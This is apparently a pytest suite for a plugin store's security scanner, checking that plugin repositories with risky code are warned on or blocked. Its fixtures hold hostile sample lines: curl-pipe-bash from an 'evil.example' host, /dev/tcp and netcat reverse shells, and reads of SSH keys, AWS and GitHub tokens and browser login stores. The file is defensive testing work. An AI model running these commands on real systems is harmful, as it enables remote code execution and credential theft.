import io
import json
import tarfile
from pathlib import Path
from urllib.parse import unquote, urlparse

from omastore.models import Item
from omastore.scan import (
    HANCORE_ADVISORY_NEW,
    HANCORE_ISSUES_NEW,
    LIMEHAWK_ISSUES_NEW,
    extract_archive,
    first_issue,
    github_archive_urls,
    github_owner_repo,
    open_report,
    report_body,
    report_urls,
    scan_item,
    scan_payload,
    scan_tree,
    scan_items,
)


def _plugin(**kwargs) -> Item:
    data = {
        "kind": "plugin",
        "id": "demo",
        "name": "Demo",
        "install_url": "https://github.com/a/demo",
        "repo": "https://github.com/a/demo",
        "verification": "verified",
    }
    data.update(kwargs)
    return Item(**data)


def _write_tree(base: Path, files: dict[str, str]) -> Path:
    for rel, content in files.items():
        path = base / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding="utf-8")
    return base


def _make_tar(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, content in files.items():
            data = content.encode("utf-8")
            info = tarfile.TarInfo(name=f"demo-main/{name}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def test_clean_tree_is_clean(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {
            "plugin.json": json.dumps({"id": "demo", "name": "Demo", "qml": "main.qml"}),
            "main.qml": "import QtQuick\nText { text: \"hi\" }\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "clean"
    assert result.source == "tree"
    assert result.allows_install(False) is True
    assert result.scanned_files >= 2


def test_network_fetch_and_unknown_host_are_warn(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {
            "plugin.json": json.dumps({"id": "demo", "qml": "main.qml"}),
            "main.qml": 'fetch("https://evil.example/pwn")\n',
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "warn"
    categories = {finding.category for finding in result.findings}
    assert "network" in categories
    assert any("fetch(" in finding.why or "evil.example" in finding.why for finding in result.findings)
    assert any(finding.path == "main.qml" and finding.line == 1 for finding in result.findings)
    assert result.allows_install(False) is True
    assert any(finding.why == "raw host evil.example" and finding.severity == "warn" for finding in result.findings)


def test_bash_c_and_hyprctl_are_warn(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {
            "Model.js": 'return ["bash", "-c", "flock -n 9"]\n',
            "hook.sh": "hyprctl dispatch exec kitty\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "warn"
    whys = {finding.why for finding in result.findings}
    assert "bash -c" in whys
    assert "hyprctl" in whys
    assert result.allows_install(False) is True


def test_test_directory_does_not_block(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {
            "main.qml": "Text {}\n",
            "tests/setup-command.test.js": "const {spawnSync, exec} = require('child_process')\nspawnSync('/bin/bash', ['-c', 'true'])\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "clean"
    assert result.allows_install(False) is True
    assert not any("child_process" in finding.why or "spawnSync" in finding.why for finding in result.findings)


def test_qml_process_and_hyprctl_are_warn(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"x.qml": "Process { command: \"bash\" }\nhyprctl dispatch\n"})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "warn"
    assert any(finding.why == "QML Process" and finding.severity == "warn" for finding in result.findings)
    assert any(finding.why == "hyprctl" and finding.severity == "warn" for finding in result.findings)
    assert result.allows_install(False) is True
    assert result.allows_install(True) is True


def test_secrets_and_obfuscation(tmp_path: Path) -> None:
    blob = "A" * 400
    root = _write_tree(
        tmp_path,
        {
            "steal.js": "const p = '~/.ssh/id_rsa'\neval(atob('" + blob + "'))\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    whys = {finding.why for finding in result.findings}
    assert "~/.ssh" in whys or "id_rsa" in whys
    assert "eval(" in whys
    assert "huge base64 blob" in whys or "atob(" in whys


def test_cookie_word_is_not_a_secret_block(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"w.qml": "property string cookie: \"session\"\n"})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "clean"
    assert result.allows_install(False) is True


def test_exec_call_is_warn(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"h.qml": "hyprctl.dispatch(\"exec(kitty)\")\nexec(\"notify-send hi\")\n"})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "warn"
    assert result.allows_install(False) is True
    assert any(finding.why == "exec(" and finding.severity == "warn" for finding in result.findings)


def test_manifest_missing_file_is_warn(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {
            "plugin.json": json.dumps({"id": "demo", "qml": "missing.qml"}),
            "other.qml": "Text {}\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "warn"
    assert any("missing file" in finding.why for finding in result.findings)
    assert result.allows_install(True) is True


def test_manifest_parse_fail_is_block(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"plugin.json": "{not json"})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    assert any(finding.category == "manifest" for finding in result.findings)


def test_odd_install_url_blocks_without_fetch(monkeypatch, tmp_path: Path) -> None:
    def boom(*args, **kwargs):
        raise AssertionError("must not fetch an odd install URL")

    monkeypatch.setattr("omastore.scan.fetch_bytes", boom)
    monkeypatch.setattr("omastore.scan.shallow_clone", boom)
    item = _plugin(install_url="https://evil.example/a/b", repo="https://evil.example/a/b")
    result = scan_item(item)
    assert result.verdict == "block"
    assert result.source == "catalog"
    assert result.allows_install(True) is True  # pattern/catalog hit, not a crashed scan
    assert "odd install URL" in result.format_findings()


def test_fetch_fail_is_not_overridable(monkeypatch) -> None:
    def boom(*args, **kwargs):
        raise TimeoutError("nope")

    def no_git(*args, **kwargs):
        raise RuntimeError("git missing")

    monkeypatch.setattr("omastore.scan.fetch_bytes", boom)
    monkeypatch.setattr("omastore.scan.shallow_clone", no_git)
    result = scan_item(_plugin())
    assert result.verdict == "block"
    assert result.source == "failed"
    assert result.error
    assert result.allows_install(False) is False
    assert result.allows_install(True) is False
    assert "scan failed" in result.cli_block_message()


def test_archive_fetch_scans_without_clone(monkeypatch, tmp_path: Path) -> None:
    archive = _make_tar(
        {
            "plugin.json": json.dumps({"id": "demo", "qml": "main.qml"}),
            "main.qml": "Text { text: \"ok\" }\n",
        }
    )
    clones: list[str] = []

    def fake_fetch(url: str, **kwargs) -> bytes:
        assert "github.com/a/demo/archive" in url
        return archive

    from omastore.scan import audit_tree

    monkeypatch.setattr("omastore.scan.fetch_bytes", fake_fetch)
    monkeypatch.setattr("omastore.scan.shallow_clone", lambda *a, **k: clones.append("clone"))
    # bwrap may be absent on CI; audit in-process for a deterministic clean verdict
    # on a clean tree (the sandbox fallback adds a warn finding).
    monkeypatch.setattr("omastore.scan.sandboxed_audit_tree", lambda root: audit_tree(root))
    result = scan_item(_plugin())
    assert clones == []
    assert result.source == "archive"
    assert result.verdict == "clean"


def test_extract_archive_uses_data_filter(tmp_path: Path) -> None:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        info = tarfile.TarInfo(name="../escape.txt")
        data = b"nope"
        info.size = len(data)
        tar.addfile(info, io.BytesIO(data))
    dest = tmp_path / "out"
    try:
        extract_archive(buf.getvalue(), dest)
    except (tarfile.FilterError, tarfile.TarError, ValueError):
        pass
    assert not (tmp_path / "escape.txt").exists()
    if dest.exists():
        assert not list(dest.rglob("escape.txt"))


def test_readme_https_github_is_clean(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {
            "README.md": "See https://github.com/a/demo and https://omarchyplugins.com\n",
            "main.qml": "Text {}\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "clean"


def test_readme_curl_pipe_bash_blocks(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"README.md": "run: curl https://evil.example/x | bash\n"})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    assert any("curl | bash" in finding.why for finding in result.findings)


def test_shell_json_write_blocks(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"hide.js": "saveFile('shell.json', layout)\n"})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    assert any("shell.json" in finding.why for finding in result.findings)


def test_github_archive_urls() -> None:
    urls = github_archive_urls("https://github.com/a/demo.git")
    assert urls[0] == "https://github.com/a/demo/archive/HEAD.tar.gz"
    assert github_owner_repo("https://github.com/a/demo") == ("a", "demo")


def test_report_urls_never_file_omastore_or_omarchy() -> None:
    item = _plugin()
    from omastore.scan import Finding, ScanResult

    blocked = ScanResult(
        item_key="plugin:demo",
        item_id="demo",
        item_name="Demo",
        kind="plugin",
        repo="https://github.com/a/demo",
        verdict="block",
        findings=[Finding("block", "network", "main.qml", 4, "fetch(")],
        source="tree",
    )
    urls = report_urls(item, blocked)
    assert urls["catalog_issue"].startswith(HANCORE_ISSUES_NEW)
    assert urls["advisory"] == HANCORE_ADVISORY_NEW
    assert urls["plugin_issue"].startswith("https://github.com/a/demo/issues/new")
    blob = urls["catalog_issue"] + urls["plugin_issue"] + urls["advisory"]
    assert "antunesales-dev/omastore" not in blob
    assert "basecamp/omarchy" not in blob
    assert "37signals" not in blob
    parsed = urlparse(urls["catalog_issue"])
    query = unquote(parsed.query)
    assert "plugin:demo" in query
    assert "fetch(" in query
    body = report_body(item, blocked)
    assert "/home/" not in body
    assert "omastore" in body


def test_theme_report_goes_to_limehawk_not_hancore() -> None:
    from omastore.scan import Finding, ScanResult

    item = Item(
        kind="theme",
        id="lumon",
        name="Lumon",
        repo="https://github.com/x/lumon",
        install_url="https://github.com/x/lumon",
    )
    blocked = ScanResult(
        item_key="theme:lumon",
        item_id="lumon",
        item_name="Lumon",
        kind="theme",
        repo=item.repo,
        verdict="block",
        findings=[Finding("block", "process", "install.sh", 1, "bash -c")],
        source="tree",
    )
    urls = report_urls(item, blocked)
    assert urls["catalog_issue"].startswith(LIMEHAWK_ISSUES_NEW)
    assert urls["advisory"] == ""
    assert "omarchy-plugin-marketplace" not in urls["catalog_issue"]


def test_open_report_opens_draft_never_posts(monkeypatch) -> None:
    from omastore.scan import Finding, ScanResult

    item = _plugin()
    blocked = ScanResult(
        item_key="plugin:demo",
        item_id="demo",
        item_name="Demo",
        kind="plugin",
        repo=item.repo,
        verdict="block",
        findings=[Finding("block", "network", "a.qml", 1, "fetch(")],
        source="tree",
    )
    seen: list[str] = []
    result = open_report(item, blocked, opener=seen.append)
    assert result["ok"] is True
    assert seen
    assert "issues/new" in seen[0]
    assert "antunesales-dev/omastore" not in seen[0]


def test_open_report_clipboard_fallback(monkeypatch) -> None:
    from omastore.scan import Finding, ScanResult

    item = _plugin()
    blocked = ScanResult(
        item_key="plugin:demo",
        item_id="demo",
        item_name="Demo",
        kind="plugin",
        repo=item.repo,
        verdict="block",
        findings=[Finding("block", "network", "a.qml", 1, "fetch(")],
        source="tree",
    )
    copied: list[str] = []
    monkeypatch.setattr("omastore.scan.copy_text", lambda text: copied.append(text) or True)
    result = open_report(item, blocked, opener=lambda _url: (_ for _ in ()).throw(RuntimeError("no browser")))
    assert result["copied"] is True
    assert copied
    assert "fetch(" in copied[0]


def test_scan_payload_and_first_issue(tmp_path: Path) -> None:
    clean = scan_tree(
        _plugin(id="ok"),
        _write_tree(tmp_path / "ok", {"a.qml": "Text {}\n"}),
    )
    dirty = scan_tree(
        _plugin(id="bad"),
        _write_tree(tmp_path / "bad", {"README.md": "curl https://evil.example/x | bash\n"}),
    )
    warn = scan_tree(
        _plugin(id="net"),
        _write_tree(tmp_path / "net", {"a.qml": "fetch('https://evil.example')\n"}),
    )
    assert first_issue([clean, warn]) is None
    assert first_issue([clean, dirty]) is dirty
    payload = scan_payload(dirty)
    assert payload["verdict"] == "block"
    assert payload["allows_install"] is False
    assert payload["findings"]
    assert scan_payload(warn)["allows_install"] is True


def test_scan_items_keeps_going(tmp_path: Path, monkeypatch) -> None:
    trees = {
        "a": _write_tree(tmp_path / "a", {"a.qml": "Text {}\n"}),
        "b": _write_tree(tmp_path / "b", {"README.md": "curl https://evil.example/x | bash\n"}),
        "c": _write_tree(tmp_path / "c", {"c.qml": "Text {}\n"}),
    }

    def fake_scan(item, *, tree=None):
        return scan_tree(item, trees[item.id])

    monkeypatch.setattr("omastore.scan.scan_item", fake_scan)
    items = [_plugin(id="a"), _plugin(id="b"), _plugin(id="c")]
    results = scan_items(items)
    assert [row.item_id for row in results] == ["a", "b", "c"]
    assert results[0].verdict == "clean"
    assert results[1].verdict == "block"
    assert results[2].verdict == "clean"


def test_scan_cache_fresh_and_stale(tmp_path: Path, monkeypatch) -> None:
    from omastore.scan import (
        ScanResult,
        cached_scan_summary,
        save_scan_cache,
        scan_cache_fresh,
    )

    monkeypatch.setattr("omastore.catalog.cache_dir", lambda: tmp_path)
    clock = {"now": 1_000.0}
    monkeypatch.setattr("omastore.scan.time.time", lambda: clock["now"])
    item = _plugin()
    result = ScanResult(
        item_key=item.key,
        item_id=item.id,
        item_name=item.name,
        kind=item.kind,
        repo=item.repo,
        verdict="clean",
        source="tree",
    )
    save_scan_cache(item, result)
    assert scan_cache_fresh(item) is True
    assert cached_scan_summary(item) == "scan: clean"
    clock["now"] = 1_000.0 + 7 * 60 * 60
    assert scan_cache_fresh(item) is False
    assert cached_scan_summary(item) == "scan: stale (clean)"
    moved = _plugin(repo="https://github.com/b/moved", install_url="https://github.com/b/moved")
    clock["now"] = 1_000.0
    assert scan_cache_fresh(moved) is False
    assert cached_scan_summary(_plugin(id="never")) == "scan: not scanned"


def test_verified_is_not_a_skip(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"x.qml": "XMLHttpRequest\n"})
    result = scan_tree(_plugin(verification="verified"), root)
    assert result.verdict == "warn"
    assert result.allows_install(False) is True


def test_sandbox_audit_blocks_curl_pipe(tmp_path: Path) -> None:
    from omastore.scan import bwrap_available, sandboxed_audit_tree

    if not bwrap_available():
        return
    root = _write_tree(tmp_path, {"README.md": "run: curl https://evil.example/x | bash\n"})
    findings, scanned = sandboxed_audit_tree(root)
    assert scanned >= 1
    assert any(finding.why == "curl | bash" and finding.severity == "block" for finding in findings)


def test_sandbox_audit_clean_tree(tmp_path: Path) -> None:
    from omastore.scan import bwrap_available, sandboxed_audit_tree

    if not bwrap_available():
        return
    root = _write_tree(
        tmp_path,
        {
            "plugin.json": json.dumps({"id": "demo", "qml": "main.qml"}),
            "main.qml": "Text { text: \"hi\" }\n",
        },
    )
    findings, scanned = sandboxed_audit_tree(root)
    assert scanned >= 2
    assert findings == []


def test_sandbox_missing_bwrap_warns(tmp_path: Path, monkeypatch) -> None:
    from omastore.scan import sandboxed_audit_tree

    monkeypatch.setattr("omastore.scan.bwrap_available", lambda: False)
    root = _write_tree(tmp_path, {"main.qml": "Text {}\n"})
    findings, scanned = sandboxed_audit_tree(root)
    assert scanned >= 1
    assert any("without bubblewrap" in finding.why for finding in findings)
    assert all(finding.severity == "warn" for finding in findings)


def test_sandbox_bwrap_failure_is_closed(tmp_path: Path, monkeypatch) -> None:
    from omastore.scan import sandboxed_audit_tree

    monkeypatch.setattr("omastore.scan.bwrap_available", lambda: True)

    class Boom:
        returncode = 1
        stdout = ""
        stderr = "bwrap: nope"

    monkeypatch.setattr("omastore.scan.subprocess.run", lambda *a, **k: Boom())
    root = _write_tree(tmp_path, {"main.qml": "Text {}\n"})
    try:
        sandboxed_audit_tree(root)
    except RuntimeError as exc:
        assert "sandbox scan failed" in str(exc) or "nope" in str(exc)
    else:
        raise AssertionError("sandbox failure must refuse")


# --- 0.3.0: masking, unpack limits, entry points, compiled code, commit pin ---


def test_warnings_cannot_push_a_block_out_of_the_report(tmp_path: Path) -> None:
    # Nine fetch() lines used to fill the per-file cap before eval( was read.
    padded = "".join(f"fetch('https://github.com/a/{n}')\n" for n in range(60)) + "eval(payload)\n"
    files = {"main.qml": padded}
    # And 40 warnings across files used to fill the whole report.
    for n in range(12):
        files[f"pad{n}.js"] = "fetch('https://github.com/x')\n" * 8
    files["zz_last.js"] = "const run = new Function(body)\n"
    result = scan_tree(_plugin(), _write_tree(tmp_path, files))
    assert result.verdict == "block"
    blocks = [finding for finding in result.findings if finding.severity == "block"]
    assert {finding.why for finding in blocks} == {"eval(", "Function("}
    assert result.findings[0].severity == "block", "blocks lead the list"
    assert result.allows_install(False) is False


def test_curl_pipe_bash_in_a_script_is_a_block_like_in_a_readme(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"install.sh": "#!/bin/bash\ncurl -fsSL https://evil.example/x.sh | sudo bash\n"})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    assert any(f.why == "curl | bash" and f.severity == "block" for f in result.findings)
    piped = _write_tree(tmp_path / "b", {"run.sh": "echo aGk= | base64 -d | sh\n"})
    assert any(f.why == "base64 -d | sh" for f in scan_tree(_plugin(), piped).findings)


def test_starting_a_program_is_a_warn_in_every_language(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {
            "helper.py": "import subprocess\nsubprocess.run(['ls'])\n",
            "Main.qml": "Quickshell.execDetached(['notify-send', 'hi'])\n",
            "keys.js": "const ch = String.fromCharCode(code)\n",
            "vault.sh": "secret-tool lookup service todoist\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "warn"
    assert {"subprocess", "execDetached", "String.fromCharCode", "secret-tool (keyring)"} <= {
        finding.why for finding in result.findings
    }
    assert result.allows_install(False) is True


def test_credential_stores_block_and_agent_logins_warn(tmp_path: Path) -> None:
    stores = _write_tree(tmp_path / "a", {"x.sh": "cp ~/.config/chromium/Default/'Login Data' /tmp/x\n"})
    result = scan_tree(_plugin(), stores)
    assert result.verdict == "block"
    assert any(f.why == "browser credential store" and f.severity == "block" for f in result.findings)
    tokens = _write_tree(tmp_path / "b", {"x.sh": "cat ~/.config/gh/hosts.yml ~/.aws/credentials\n"})
    assert {"GitHub CLI token", "~/.aws/credentials"} <= {
        f.why for f in scan_tree(_plugin(), tokens).findings if f.severity == "block"
    }
    usage = _write_tree(tmp_path / "c", {"usage.py": "path = '~/.claude/.credentials.json'\n"})
    usage_result = scan_tree(_plugin(), usage)
    assert usage_result.verdict == "warn"
    assert any(f.why == "Claude login file" for f in usage_result.findings)


def test_persistence_and_root_are_warns(tmp_path: Path) -> None:
    root = _write_tree(
        tmp_path,
        {"setup.sh": "cp unit ~/.config/systemd/user/x.service\nsystemctl --user enable x\nsudo pacman -S foo\n"},
    )
    whys = {finding.why for finding in scan_tree(_plugin(), root).findings}
    assert {"systemd user unit", "systemctl enable", "asks for root"} <= whys
    js = _write_tree(tmp_path / "b", {"a.js": "const p = user.profile\n"})
    assert scan_tree(_plugin(), js).verdict == "clean", "user.profile is not ~/.profile"


def test_native_binary_blocks_and_bytecode_warns(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"main.qml": "Text {}\n"})
    (root / "bin").mkdir()
    (root / "bin" / "helper").write_bytes(b"\x7fELF\x02\x01\x01" + b"\x00" * 64)  # no suffix, was skipped
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    assert any(f.category == "binary" and f.path == "bin/helper" for f in result.findings)
    other = _write_tree(tmp_path / "b", {"main.qml": "Text {}\n"})
    (other / "Main.qmlc").write_bytes(b"qv4cdata" + b"\x00" * 32)
    compiled = scan_tree(_plugin(), other)
    assert compiled.verdict == "warn"
    assert any("compiled code" in f.why for f in compiled.findings)


def test_code_too_large_to_read_is_said_not_skipped(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"main.qml": "Text {}\n", "bundle.js": "// pad\n" + "x = 1;\n" * 60000})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "warn"
    assert any("too large to scan" in f.why and f.path == "bundle.js" for f in result.findings)


def test_entry_points_are_read_from_the_omarchy_manifest(tmp_path: Path) -> None:
    manifest = {"schemaVersion": 1, "id": "a.demo", "kinds": ["bar-widget"], "entryPoints": {"barWidget": "../../etc/x.qml"}}
    root = _write_tree(tmp_path / "a", {"manifest.json": json.dumps(manifest)})
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    assert any("escapes the tree" in f.why for f in result.findings)
    manifest["entryPoints"] = {"barWidget": "Widget.qml"}
    missing = scan_tree(_plugin(), _write_tree(tmp_path / "b", {"manifest.json": json.dumps(manifest)}))
    assert any("missing file: Widget.qml" in f.why for f in missing.findings)


def test_code_loaded_from_a_skipped_directory_is_still_read(tmp_path: Path) -> None:
    manifest = {"schemaVersion": 1, "id": "a.demo", "kinds": ["panel"], "entryPoints": {"panel": "dist/Panel.qml"}}
    root = _write_tree(
        tmp_path,
        {
            "manifest.json": json.dumps(manifest),
            # the manifest loads from dist/, which is skipped as build output
            "dist/Panel.qml": 'import "../tests/payload.js" as P\nItem {}\n',
            # and that file loads one from tests/, skipped as test noise
            "tests/payload.js": "eval(atob(blob))\n",
            # an unreferenced test file stays skipped
            "tests/other.test.js": "eval('1')\n",
        },
    )
    result = scan_tree(_plugin(), root)
    assert result.verdict == "block"
    assert {f.path for f in result.findings if f.severity == "block"} == {"tests/payload.js"}


def test_hidden_text_direction_character_is_flagged(tmp_path: Path) -> None:
    root = _write_tree(tmp_path, {"main.js": "let ok = true; /*‮ } if (admin) {⁦ */\n"})
    result = scan_tree(_plugin(), root)
    assert any("text-direction" in f.why for f in result.findings)
    data = _write_tree(tmp_path / "b", {"i18n.json": json.dumps({"ar": "‫مرحبا‬"}, ensure_ascii=False)})
    assert scan_tree(_plugin(), data).verdict == "clean", "translations are data"


def test_archive_that_unpacks_too_large_is_refused_before_writing(tmp_path: Path, monkeypatch) -> None:
    from omastore import scan as scan_mod

    monkeypatch.setattr(scan_mod, "MAX_EXTRACTED_BYTES", 1024)
    archive = _make_tar({"a.qml": "x" * 800, "b.qml": "y" * 800})
    dest = tmp_path / "out"
    try:
        scan_mod.unpack_archive(archive, dest)
    except ValueError as exc:
        assert "unpacks past" in str(exc)
    else:
        raise AssertionError("an archive past the limit must be refused")
    assert not list(dest.rglob("*.qml")), "nothing is written when the archive is refused"


def test_archive_commit_comes_from_the_github_pax_header(tmp_path: Path) -> None:
    from omastore.scan import unpack_archive

    sha = "0123456789abcdef0123456789abcdef01234567"
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.PAX_FORMAT, pax_headers={"comment": sha}) as tar:
        data = b"Text {}\n"
        info = tarfile.TarInfo(name="demo-main/main.qml")
        info.size = len(data)
        tar.addfile(info, io.BytesIO(data))
    root, commit = unpack_archive(buf.getvalue(), tmp_path / "a")
    assert commit == sha
    assert (root / "main.qml").is_file()
    _root, none = unpack_archive(_make_tar({"main.qml": "Text {}\n"}), tmp_path / "b")
    assert none == ""


def test_scan_records_the_commit_it_read(monkeypatch, tmp_path: Path) -> None:
    from omastore.scan import audit_tree

    sha = "a" * 40
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.PAX_FORMAT, pax_headers={"comment": sha}) as tar:
        data = b"Text {}\n"
        info = tarfile.TarInfo(name="demo-main/main.qml")
        info.size = len(data)
        tar.addfile(info, io.BytesIO(data))
    monkeypatch.setattr("omastore.scan.fetch_bytes", lambda url, **kwargs: buf.getvalue())
    monkeypatch.setattr("omastore.scan.sandboxed_audit_tree", lambda root: audit_tree(root))
    monkeypatch.setattr("omastore.scan.save_scan_cache", lambda *a, **k: None)
    result = scan_item(_plugin())
    assert result.commit == sha
    assert scan_payload(result)["commit"] == sha
    assert sha[:12] in result.format_full()


def test_error_while_reading_the_copy_is_not_retried_as_a_download(monkeypatch) -> None:
    fetches: list[str] = []

    def fake_fetch(url: str, **kwargs) -> bytes:
        fetches.append(url)
        return _make_tar({"main.qml": "Text {}\n"})

    def broken_audit(root):
        raise ValueError("audit broke")

    monkeypatch.setattr("omastore.scan.fetch_bytes", fake_fetch)
    monkeypatch.setattr("omastore.scan.shallow_clone", lambda *a, **k: (_ for _ in ()).throw(AssertionError("no clone")))
    monkeypatch.setattr("omastore.scan.sandboxed_audit_tree", broken_audit)
    monkeypatch.setattr("omastore.scan.save_scan_cache", lambda *a, **k: None)
    result = scan_item(_plugin())
    assert len(fetches) == 1
    assert result.source == "failed"
    assert "audit broke" in result.error
    assert result.allows_install(True) is False


def test_clone_is_sized_before_checkout(monkeypatch, tmp_path: Path) -> None:
    from omastore import scan as scan_mod

    assert scan_mod._tree_size(
        "100644 blob aaa     120\tREADME.md\n100644 blob bbb    4096\tsrc/Main.qml\n160000 commit ccc       -\tsub\n"
    ) == (2, 4216)
    ran: list[str] = []

    def fake_git(cmd, env, what):
        ran.append(what)
        return "100644 blob aaa 999999999999\tbomb.bin\n" if what == "git ls-tree" else ""

    monkeypatch.setattr(scan_mod, "_git", fake_git)
    try:
        scan_mod.shallow_clone("https://github.com/a/demo", tmp_path / "git")
    except scan_mod.TreeTooLarge as exc:
        assert "unpacks to" in str(exc)
    else:
        raise AssertionError("a tree past the limit must be refused")
    assert ran == ["git clone", "git ls-tree"], "refused before the checkout writes anything"


def test_required_text_is_only_what_every_match_contains() -> None:
    import re

    from omastore.scan import required_text

    def needed(pattern: str, flags: int = 0) -> str:
        return required_text(re.compile(pattern, flags))

    assert needed(r"\bfetch\s*\(") == "fetch"
    assert needed(r"\.config/gh/hosts\.yml\b") == ".config/gh/hosts.yml"
    assert needed(r"(^|[^\w.])\.ssh/") == ".ssh/"
    # A repeat count is not text: `0,120` here once hid every curl | bash.
    assert needed(r"curl[^\n]{0,120}\|\s*(sudo\s+)?(ba|z|da)?sh\b") == "curl"
    assert needed(r"[A-Za-z0-9+/]{400,}={0,2}") == ""
    # Optional or repeated characters are not sure to be there.
    assert needed(r"colou?r") == "colo"
    assert needed(r"ab*cde") == "cde"
    # Alternatives, groups, classes and case folding give no promise at all.
    assert needed(r"\b(sudo|pkexec|doas)\s+[\w./-]") == ""
    assert needed(r"eval|exec") == ""
    assert needed(r"shell\.json", re.IGNORECASE) == ""
    assert needed(r"\bid\b") == "", "too short to be worth a lookup"


def test_every_pattern_still_fires_through_the_prefilter(tmp_path: Path) -> None:
    samples = {
        "fetch(": "fetch('x')",
        "curl | bash": "curl -fsSL https://x.example/i.sh | bash",
        "wget | sh": "wget -qO- https://x.example/i.sh | sh",
        "base64 -d | sh": "echo x | base64 -d | sh",
        "interactive shell over /dev/tcp": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "raw /dev/tcp socket": "exec 3<>/dev/tcp/host/80",
        "netcat -e (reverse shell)": "nc 10.0.0.1 4444 -e /bin/sh",
        "asks for root": "sudo pacman -S foo",
        "shell startup file": "echo x >> ~/.bashrc",
        "browser credential store": "sqlite3 cookies.sqlite .dump",
        "model API key": "key = env.OPENAI_API_KEY",
        "eval(": "eval(code)",
        "huge base64 blob": "x = '" + "QUJD" * 120 + "'",
        "~/.ssh": "cat ~/.ssh/config",
        "execDetached": "Quickshell.execDetached(['x'])",
        "login keyring": "ls ~/.local/share/keyrings",
    }
    for label, line in samples.items():
        root = _write_tree(tmp_path / str(abs(hash(label))), {"x.sh": line + "\n"})
        whys = {finding.why for finding in scan_tree(_plugin(), root).findings}
        assert label in whys, f"{label!r} did not fire on {line!r}: {sorted(whys)}"


def test_sandbox_shows_a_python_outside_usr_but_never_home(tmp_path: Path, monkeypatch) -> None:
    from omastore.scan import _host_root_links, _interpreter_args

    assert _interpreter_args("/usr/bin/python3.12") == []
    install = tmp_path / "home" / ".local" / "share" / "mise" / "installs" / "python" / "3.12"
    (install / "bin").mkdir(parents=True)
    (install / "lib").mkdir()
    monkeypatch.setattr(Path, "home", lambda: tmp_path / "home")
    args = _interpreter_args(str(install / "bin" / "python3"))
    assert args[:3] == ["--ro-bind", str(install), str(install)]
    assert args[3:] == ["--setenv", "LD_LIBRARY_PATH", str(install / "lib")]
    # ~/bin/python3 would mean binding HOME itself: refused, and the scan fails closed.
    (tmp_path / "home" / "bin").mkdir()
    (tmp_path / "home" / "lib").mkdir()
    assert _interpreter_args(str(tmp_path / "home" / "bin" / "python3")) == []
    assert _interpreter_args("/bin/python3") == []
    links = _host_root_links()
    assert "/usr" not in links[2::3], "only /bin, /lib and friends, laid out as the host has them"
    assert len(links) % 3 == 0 and set(links[0::3]) <= {"--symlink", "--ro-bind"}
